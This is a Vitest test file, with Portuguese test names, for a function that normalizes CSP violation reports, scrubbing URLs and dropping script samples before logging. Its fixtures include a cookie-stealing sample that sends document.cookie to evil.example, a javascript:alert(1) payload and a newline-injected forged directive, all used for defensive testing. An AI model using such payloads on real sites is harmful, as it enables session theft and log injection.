import { describe, expect, it } from 'vitest';
import { normalizeCspReports } from '@/lib/csp-report';

describe('Normalização de relatórios de violação de CSP', () => {
  it('aceita o formato legado report-uri (application/csp-report) e remove query/fragmento', () => {
    const body = {
      'csp-report': {
        'document-uri': 'https://app.neuroponto.com.br/ativar?token=SEGREDO#x',
        'blocked-uri': 'https://evil.example/x.js?c=1',
        'violated-directive': 'script-src-elem',
        'effective-directive': 'script-src-elem',
        disposition: 'enforce',
        'source-file': 'https://app.neuroponto.com.br/_next/static/chunks/a.js?v=2',
        'line-number': 10,
        'column-number': 5,
        'script-sample': '',
        'status-code': 200,
      },
    };
    expect(normalizeCspReports(body, 'application/csp-report')).toEqual([
      {
        documentUrl: 'https://app.neuroponto.com.br/ativar',
        blockedUrl: 'https://evil.example/x.js',
        directive: 'script-src-elem',
        disposition: 'enforce',
        sourceFile: 'https://app.neuroponto.com.br/_next/static/chunks/a.js',
        line: 10,
        column: 5,
      },
    ]);
  });

  it('aceita a Reporting API (application/reports+json) e ignora relatórios que não são CSP', () => {
    const body = [
      {
        type: 'csp-violation',
        age: 10,
        url: 'https://app.neuroponto.com.br/ponto',
        user_agent: 'Mozilla/5.0',
        body: {
          documentURL: 'https://app.neuroponto.com.br/ponto?x=1',
          blockedURL: 'inline',
          effectiveDirective: 'script-src-attr',
          disposition: 'enforce',
          sample: 'window.__xss = true; fetch("https://evil.example/" + document.cookie)',
          lineNumber: 1,
          columnNumber: 0,
          statusCode: 200,
        },
      },
      { type: 'deprecation', body: { id: 'x' } },
    ];
    const [report, ...rest] = normalizeCspReports(body, 'application/reports+json');
    expect(rest).toEqual([]);
    expect(report).toMatchObject({
      documentUrl: 'https://app.neuroponto.com.br/ponto',
      blockedUrl: 'inline',
      directive: 'script-src-attr',
      disposition: 'enforce',
    });
    // A04-02: a amostra (trecho da página/script) não é necessária ao diagnóstico e não vai ao log.
    expect(report).not.toHaveProperty('sample');
    expect(JSON.stringify(report)).not.toContain('document.cookie');
  });

  it('mantém palavras-chave (inline/eval/data) e reduz URLs data:/blob: ao esquema', () => {
    const make = (blocked: string) => ({
      'csp-report': { 'document-uri': 'https://a.b/', 'blocked-uri': blocked, 'violated-directive': 'img-src' },
    });
    expect(normalizeCspReports(make('eval'), 'application/csp-report')[0]!.blockedUrl).toBe('eval');
    expect(normalizeCspReports(make('data:image/png;base64,AAAA'), 'application/csp-report')[0]!.blockedUrl).toBe('data:');
    expect(normalizeCspReports(make('blob:https://a.b/123'), 'application/csp-report')[0]!.blockedUrl).toBe('blob:');
    expect(normalizeCspReports(make('javascript:alert(1)'), 'application/csp-report')[0]!.blockedUrl).toBe('javascript:');
  });

  it('descarta entradas malformadas, diretivas inválidas e limita a 20 relatórios por requisição', () => {
    expect(normalizeCspReports(null, 'application/csp-report')).toEqual([]);
    expect(normalizeCspReports({ foo: 1 }, 'application/csp-report')).toEqual([]);
    expect(normalizeCspReports('x', 'application/reports+json')).toEqual([]);
    expect(
      normalizeCspReports(
        { 'csp-report': { 'document-uri': 'https://a.b/', 'violated-directive': 'script-src\n{"forjado":1}' } },
        'application/csp-report',
      ),
    ).toEqual([]);

    const many = Array.from({ length: 50 }, () => ({
      type: 'csp-violation',
      body: { documentURL: 'https://a.b/', blockedURL: 'inline', effectiveDirective: 'script-src-elem' },
    }));
    expect(normalizeCspReports(many, 'application/reports+json')).toHaveLength(20);
  });

  it('rejeita content-type desconhecido', () => {
    expect(normalizeCspReports({ 'csp-report': {} }, 'text/plain')).toEqual([]);
  });
});
